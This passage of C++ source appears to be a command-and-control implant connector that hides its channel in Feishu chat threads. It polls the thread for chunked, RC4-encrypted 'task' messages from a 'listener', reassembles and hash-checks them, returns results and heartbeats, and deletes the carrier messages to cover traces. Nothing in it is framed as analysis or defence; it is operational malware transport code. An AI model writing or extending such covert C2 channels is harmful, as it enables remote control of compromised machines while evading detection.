void ConnectorFeishuChat::RememberPhysical(const CHAR*id){if(!id||SeenPhysical(id))return;if(recent_physical_count==4096){func->LocalFree(recent_physical_ids[0]);memmove(recent_physical_ids,recent_physical_ids+1,4095*sizeof(CHAR*));recent_physical_count--;}recent_physical_ids[recent_physical_count++]=Dup(func,id);SaveCheckpoint();}
void ConnectorFeishuChat::RememberLogical(const CHAR*id){if(!id||SeenLogical(id))return;if(recent_logical_count==4096){func->LocalFree(recent_logical_ids[0]);memmove(recent_logical_ids,recent_logical_ids+1,4095*sizeof(CHAR*));recent_logical_count--;}recent_logical_ids[recent_logical_count++]=Dup(func,id);SaveCheckpoint();}

// Durable local checkpoint. It contains only opaque cursors/high-water and bounded
// delivered IDs; credentials and access tokens are never written to disk.
void ConnectorFeishuChat::SaveCheckpoint()
{
    if(!agent_id_hex)return;CHAR name[96];ApiWin->snprintf(name,sizeof(name),"feishu_chat_%s_checkpoint.json",agent_id_hex);HANDLE h=ApiWin->CreateFileA(name,GENERIC_WRITE,FILE_SHARE_READ,NULL,CREATE_ALWAYS,FILE_ATTRIBUTE_NORMAL,NULL);if(h==INVALID_HANDLE_VALUE)return;
    ULONG cap=1024+(recent_physical_count+recent_logical_count)*128;CHAR*b=(CHAR*)func->LocalAlloc(LPTR,cap);if(!b){ApiNt->NtClose(h);return;}ULONG n=0;Append(b,cap,&n,"{\"chat_page_token\":\"");if(chat_page_token)TransportJsonAppendEscaped(b,cap,&n,chat_page_token);Append(b,cap,&n,"\",\"thread_page_token\":\"");if(thread_page_token)TransportJsonAppendEscaped(b,cap,&n,thread_page_token);Append(b,cap,&n,"\",\"thread_high_water_time\":\"");if(thread_high_water_time)TransportJsonAppendEscaped(b,cap,&n,thread_high_water_time);Append(b,cap,&n,"\",\"thread_high_water_id\":\"");if(thread_high_water_id)TransportJsonAppendEscaped(b,cap,&n,thread_high_water_id);Append(b,cap,&n,"\",\"physical\":[");ULONG start=recent_physical_count>256?recent_physical_count-256:0;for(ULONG i=start;i<recent_physical_count;i++){if(i>start)Append(b,cap,&n,",");Append(b,cap,&n,"\"");TransportJsonAppendEscaped(b,cap,&n,recent_physical_ids[i]);Append(b,cap,&n,"\"");}Append(b,cap,&n,"],\"logical\":[");start=recent_logical_count>256?recent_logical_count-256:0;for(ULONG i=start;i<recent_logical_count;i++){if(i>start)Append(b,cap,&n,",");Append(b,cap,&n,"\"");TransportJsonAppendEscaped(b,cap,&n,recent_logical_ids[i]);Append(b,cap,&n,"\"");}Append(b,cap,&n,"]}");DWORD w=0;ApiWin->WriteFile(h,b,n,&w,NULL);ApiNt->NtClose(h);func->LocalFree(b);
}

void ConnectorFeishuChat::LoadCheckpoint()
{
    if(!agent_id_hex||!func->ReadFile)return;CHAR name[96];ApiWin->snprintf(name,sizeof(name),"feishu_chat_%s_checkpoint.json",agent_id_hex);HANDLE h=ApiWin->CreateFileA(name,GENERIC_READ,FILE_SHARE_READ|FILE_SHARE_WRITE,NULL,OPEN_EXISTING,FILE_ATTRIBUTE_NORMAL,NULL);if(h==INVALID_HANDLE_VALUE)return;ULONG cap=512*1024;CHAR*b=(CHAR*)func->LocalAlloc(LPTR,cap);DWORD got=0;if(b&&func->ReadFile(h,b,cap-1,&got,NULL)){b[got]=0;chat_page_token=TransportJsonExtractString(b,"chat_page_token",func->LocalAlloc);thread_page_token=TransportJsonExtractString(b,"thread_page_token",func->LocalAlloc);thread_high_water_time=TransportJsonExtractString(b,"thread_high_water_time",func->LocalAlloc);thread_high_water_id=TransportJsonExtractString(b,"thread_high_water_id",func->LocalAlloc);if(chat_page_token&&!StrLenA(chat_page_token)){func->LocalFree(chat_page_token);chat_page_token=NULL;}if(thread_page_token&&!StrLenA(thread_page_token)){func->LocalFree(thread_page_token);thread_page_token=NULL;}
        CHAR*arrays[2]={Find(b,"\"physical\":["),Find(b,"\"logical\":[")};for(int a=0;a<2;a++){CHAR*p=arrays[a];if(!p)continue;p=StrChrA(p,'[');if(!p)continue;p++;while(*p&&*p!=']'){while(*p&&*p!='\"'&&*p!=']')p++;if(*p!= '\"')break;CHAR*s=++p;while(*p&&*p!='\"')p++;if(*p!='\"')break;ULONG n=(ULONG)(p-s);if(n&&n<256){CHAR*v=(CHAR*)func->LocalAlloc(LPTR,n+1);memcpy(v,s,n);if(a==0&&recent_physical_count<4096)recent_physical_ids[recent_physical_count++]=v;else if(a==1&&recent_logical_count<4096)recent_logical_ids[recent_logical_count++]=v;else func->LocalFree(v);}p++;}}
    }if(b)func->LocalFree(b);ApiNt->NtClose(h);
}

void ConnectorFeishuChat::ResetChunkState(){if(chunk_parts){for(ULONG i=0;i<chunk_total;i++)if(chunk_parts[i])func->LocalFree(chunk_parts[i]);func->LocalFree(chunk_parts);}if(chunk_part_sizes)func->LocalFree(chunk_part_sizes);if(chunk_message_ids){for(ULONG i=0;i<chunk_total;i++)if(chunk_message_ids[i])func->LocalFree(chunk_message_ids[i]);func->LocalFree(chunk_message_ids);}if(chunk_msg_id)func->LocalFree(chunk_msg_id);if(chunk_sha256)func->LocalFree(chunk_sha256);chunk_parts=NULL;chunk_part_sizes=NULL;chunk_message_ids=NULL;chunk_msg_id=NULL;chunk_sha256=NULL;chunk_total=chunk_count=chunk_encoded_size=0;}

BOOL ConnectorFeishuChat::ConsumeTaskChunk(const CHAR* msgID,const CHAR* sha256,const CHAR* data,const CHAR* messageID,ULONG chunkIndex,ULONG chunkTotal,ULONG encodedSize)
{
    if(!msgID||!sha256||!data||!messageID||chunkTotal<1||chunkTotal>FEISHU_CHAT_MAX_CHUNKS||chunkIndex>=chunkTotal||encodedSize>FEISHU_CHAT_MAX_CHUNKS*FEISHU_CHAT_RAW_CHUNK)return FALSE;
    if(SeenLogical(msgID)){RememberPhysical(messageID);DeleteMessage(messageID,TRUE);return FALSE;}

    ULONG partSize=0;
    BYTE*part=TransportBase64Decode(data,&partSize,func->LocalAlloc,func->LocalFree);
    if(!part&&partSize!=0){FCHAT_WARN("task chunk base64 decode failed msg=%s index=%u",msgID,chunkIndex);return FALSE;}

    if(!chunk_msg_id){
        chunk_msg_id=Dup(func,msgID);chunk_sha256=Dup(func,sha256);chunk_total=chunkTotal;chunk_encoded_size=encodedSize;
        chunk_parts=(BYTE**)func->LocalAlloc(LPTR,chunk_total*sizeof(BYTE*));
        chunk_part_sizes=(ULONG*)func->LocalAlloc(LPTR,chunk_total*sizeof(ULONG));
        chunk_message_ids=(CHAR**)func->LocalAlloc(LPTR,chunk_total*sizeof(CHAR*));
        if(!chunk_msg_id||!chunk_sha256||!chunk_parts||!chunk_part_sizes||!chunk_message_ids){
            FCHAT_ERROR("task chunk state allocation failed total=%u",chunk_total);
            if(part)func->LocalFree(part);ResetChunkState();return FALSE;
        }
        FCHAT_INFO("task assembly started msg=%s chunks=%u size=%u",msgID,chunkTotal,encodedSize);
    }else if(!Eq(chunk_msg_id,msgID)){
        // Complete the newest logical task selected at the head of this scan.
        // Older/newer logical messages must not destroy an in-progress assembly.
        if(part)func->LocalFree(part);return FALSE;
    }

    if(!Eq(chunk_sha256,sha256)||chunk_total!=chunkTotal||chunk_encoded_size!=encodedSize){
        FCHAT_WARN("conflicting task chunk metadata msg=%s",msgID);
        if(part)func->LocalFree(part);ResetChunkState();return FALSE;
    }
    if(chunk_parts[chunkIndex]){
        BOOL same=chunk_part_sizes[chunkIndex]==partSize&&(partSize==0||memcmp(chunk_parts[chunkIndex],part,partSize)==0);
        if(part)func->LocalFree(part);
        if(!same){FCHAT_WARN("conflicting duplicate task chunk msg=%s index=%u",msgID,chunkIndex);ResetChunkState();}
        return FALSE;
    }

    CHAR*physical=Dup(func,messageID);
    if(!physical){if(part)func->LocalFree(part);FCHAT_ERROR("task message id allocation failed");ResetChunkState();return FALSE;}
    chunk_parts[chunkIndex]=part;chunk_part_sizes[chunkIndex]=partSize;chunk_message_ids[chunkIndex]=physical;chunk_count++;
    FCHAT_DEBUG("task chunk received msg=%s index=%u/%u bytes=%u",msgID,chunkIndex+1,chunkTotal,partSize);
    if(chunk_count!=chunk_total)return FALSE;

    ULONG totalSize=0;
    for(ULONG i=0;i<chunk_total;i++){
        if(!chunk_message_ids[i]||(chunk_part_sizes[i]&&!chunk_parts[i])||totalSize>chunk_encoded_size||chunk_part_sizes[i]>chunk_encoded_size-totalSize){
            FCHAT_WARN("task assembly bounds failed msg=%s index=%u",msgID,i);ResetChunkState();return FALSE;
        }
        totalSize+=chunk_part_sizes[i];
    }
    if(totalSize!=chunk_encoded_size){FCHAT_WARN("task assembly size mismatch msg=%s got=%u expected=%u",msgID,totalSize,chunk_encoded_size);ResetChunkState();return FALSE;}
    BYTE*all=(BYTE*)func->LocalAlloc(LPTR,totalSize?totalSize:1);
    if(!all){FCHAT_ERROR("task assembly allocation failed bytes=%u",totalSize);ResetChunkState();return FALSE;}
    ULONG offset=0;
    for(ULONG i=0;i<chunk_total;i++){if(chunk_part_sizes[i])memcpy(all+offset,chunk_parts[i],chunk_part_sizes[i]);offset+=chunk_part_sizes[i];}
    CHAR got[65];SHAHex(all,totalSize,got);
    if(!Eq(got,chunk_sha256)){FCHAT_WARN("task assembly hash mismatch msg=%s",msgID);func->LocalFree(all);ResetChunkState();return FALSE;}

    RecvClear();recv_buffer=all;recv_size_val=totalSize;RememberLogical(chunk_msg_id);
    for(ULONG i=0;i<chunk_total;i++){RememberPhysical(chunk_message_ids[i]);DeleteMessage(chunk_message_ids[i],TRUE);}
    FCHAT_INFO("task assembly completed msg=%s chunks=%u bytes=%u",msgID,chunk_total,totalSize);
    ResetChunkState();return TRUE;
}

BOOL ConnectorFeishuChat::PollTasks()
{
    if(!thread_id||!hello_message_id)return FALSE;
    BOOL foundServer=connected;
    if(recv_buffer)return foundServer;
    // Always rescan from the newest page. Persisting a descending-list page token
    // skips tasks created after that token and was the cause of post-upload stalls.
    if(thread_page_token){func->LocalFree(thread_page_token);thread_page_token=NULL;}
    ResetChunkState();
    CHAR*cursor=NULL;
    // Fetch one carrier message per response. Feishu embeds the full base64 task
    // chunk inside JSON; batching several near-limit messages made WinINet stall
    // on the large list response before reassembly could begin.
    for(ULONG page=0;page<FEISHU_CHAT_MAX_CHUNKS&&!recv_buffer;page++){
        CHAR th[1024],tok[1024],path[3072];UrlEncode(thread_id,th,sizeof(th));
        if(cursor){UrlEncode(cursor,tok,sizeof(tok));ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/messages?container_id_type=thread&container_id=%s&sort_type=ByCreateTimeDesc&page_size=1&page_token=%s",th,tok);}
        else ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/messages?container_id_type=thread&container_id=%s&sort_type=ByCreateTimeDesc&page_size=1",th);
        BYTE*r=NULL;ULONG rs=0;DWORD st=0;
        if(!HttpJson("GET",path,NULL,&r,&rs,&st,TRUE)){if(cursor)func->LocalFree(cursor);ResetChunkState();return FALSE;}
        // Copy pagination metadata before parsing/unescaping large message
        // objects. This keeps the footer independent from task-envelope work.
        BOOL more=JsonBool((CHAR*)r,"has_more",FALSE);
        CHAR*nextTok=TransportJsonExtractString((CHAR*)r,"page_token",func->LocalAlloc);
        CHAR*p=(CHAR*)r;
        while(!recv_buffer&&(p=Find(p,"\"message_id\""))!=NULL){
            CHAR*objStart=NULL,*objEnd=NULL;if(!JsonContainingObject((CHAR*)r,p,&objStart,&objEnd)){p+=12;continue;}
            CHAR*mid=TransportJsonExtractStringInRange(objStart,objEnd,"message_id",func->LocalAlloc),*root=TransportJsonExtractStringInRange(objStart,objEnd,"root_id",func->LocalAlloc),*parent=TransportJsonExtractStringInRange(objStart,objEnd,"parent_id",func->LocalAlloc),*thr=TransportJsonExtractStringInRange(objStart,objEnd,"thread_id",func->LocalAlloc),*ct=TransportJsonExtractStringInRange(objStart,objEnd,"content",func->LocalAlloc);
            if(mid&&root&&parent&&thr&&ct&&JsonUnescapeInPlace(ct)&&Eq(root,hello_message_id)&&Eq(parent,hello_message_id)&&Eq(thr,thread_id)&&!SeenPhysical(mid)){
                CHAR*txt=TransportJsonExtractString(ct,"text",func->LocalAlloc);
                if(txt&&JsonUnescapeInPlace(txt)){
                    CHAR*proto=TransportJsonExtractString(txt,"protocol",func->LocalAlloc),*aid=TransportJsonExtractString(txt,"agent_id",func->LocalAlloc),*dir=TransportJsonExtractString(txt,"direction",func->LocalAlloc),*creator=TransportJsonExtractString(txt,"created_by",func->LocalAlloc),*kind=TransportJsonExtractString(txt,"kind",func->LocalAlloc),*msg=TransportJsonExtractString(txt,"msg_id",func->LocalAlloc),*ack=TransportJsonExtractString(txt,"ack_for",func->LocalAlloc),*sha=TransportJsonExtractString(txt,"sha256",func->LocalAlloc),*dat=TransportJsonExtractString(txt,"data",func->LocalAlloc);
                    long v=JsonInt(txt,"v",0),seq=JsonInt(txt,"chunk_index",-1),total=JsonInt(txt,"chunk_total",0),esz=JsonInt(txt,"encoded_size",-1);
                    BOOL identity=v==1&&Eq(proto,"feishu_chat")&&Eq(aid,agent_id_hex)&&Eq(dir,"listener_to_agent")&&Eq(creator,"listener");
                    if(identity&&Eq(kind,"server_hello")&&ack&&!foundServer){foundServer=TRUE;connected=TRUE;FCHAT_INFO("server_hello accepted");}
                    else if(identity&&Eq(kind,"task")&&foundServer&&msg&&sha&&dat&&seq>=0&&total>=1&&total<=FEISHU_CHAT_MAX_CHUNKS&&seq<total&&esz>=0&&esz<=FEISHU_CHAT_MAX_CHUNKS*FEISHU_CHAT_RAW_CHUNK)ConsumeTaskChunk(msg,sha,dat,mid,(ULONG)seq,(ULONG)total,(ULONG)esz);
                    if(proto)func->LocalFree(proto);if(aid)func->LocalFree(aid);if(dir)func->LocalFree(dir);if(creator)func->LocalFree(creator);if(kind)func->LocalFree(kind);if(msg)func->LocalFree(msg);if(ack)func->LocalFree(ack);if(sha)func->LocalFree(sha);if(dat)func->LocalFree(dat);func->LocalFree(txt);
                }
            }
            if(mid)func->LocalFree(mid);if(root)func->LocalFree(root);if(parent)func->LocalFree(parent);if(thr)func->LocalFree(thr);if(ct)func->LocalFree(ct);p=objEnd;
        }
        func->LocalFree(r);
        BOOL repeated=cursor&&nextTok&&Eq(cursor,nextTok);if(cursor)func->LocalFree(cursor);cursor=NULL;
        if(recv_buffer||!more||!nextTok||!StrLenA(nextTok)||repeated){if(nextTok)func->LocalFree(nextTok);break;}cursor=nextTok;
    }
    if(cursor)func->LocalFree(cursor);if(!recv_buffer)ResetChunkState();SaveCheckpoint();return foundServer;
}

BOOL ConnectorFeishuChat::WaitForConnection(){if(connected)return TRUE;if(!RefreshAccessToken(FALSE))return FALSE;if(!ResolveOrCreateChat())return FALSE;return DoHandshake();}
BOOL ConnectorFeishuChat::IsConnected(){return connected;}
void ConnectorFeishuChat::Disconnect(){connected=FALSE;RecvClear();ResetChunkState();}
void ConnectorFeishuChat::Exchange(BYTE*plainData,ULONG plainSize,BYTE*sessionKey){if(plainSize){EncryptRC4(plainData,plainSize,sessionKey,16);if(!SendUplink(plainData,plainSize,"result"))FCHAT_WARN("result send failed size=%d",plainSize);}else if(!SendUplink(NULL,0,"heartbeat"))FCHAT_WARN("heartbeat send failed");PollTasks();if(recv_buffer&&recv_size_val)DecryptRC4(recv_buffer,recv_size_val,sessionKey,16);}
BYTE* ConnectorFeishuChat::RecvData(){return recv_buffer;}int ConnectorFeishuChat::RecvSize(){return(int)recv_size_val;}void ConnectorFeishuChat::RecvClear(){if(recv_buffer){func->LocalFree(recv_buffer);recv_buffer=NULL;}recv_size_val=0;}
void ConnectorFeishuChat::Sleep(HANDLE wakeupEvent,ULONG workingSleep,ULONG sleepDelay,ULONG jitter,BOOL hasOutput){ULONG ms=poll_interval*1000;if(wakeupEvent)WaitForSingleObject(wakeupEvent,ms);else::Sleep(ms);}
void ConnectorFeishuChat::ResetCarrierState(){if(access_token){func->LocalFree(access_token);access_token=NULL;}if(tenant_key){func->LocalFree(tenant_key);tenant_key=NULL;}if(chat_id){func->LocalFree(chat_id);chat_id=NULL;}if(hello_message_id){func->LocalFree(hello_message_id);hello_message_id=NULL;}if(thread_id){func->LocalFree(thread_id);thread_id=NULL;}if(chat_page_token){func->LocalFree(chat_page_token);chat_page_token=NULL;}if(thread_page_token){func->LocalFree(thread_page_token);thread_page_token=NULL;}if(thread_high_water_time){func->LocalFree(thread_high_water_time);thread_high_water_time=NULL;}if(thread_high_water_id){func->LocalFree(thread_high_water_id);thread_high_water_id=NULL;}token_expiry_ms=0;}
void ConnectorFeishuChat::CloseConnector(){Disconnect();ResetCarrierState();}
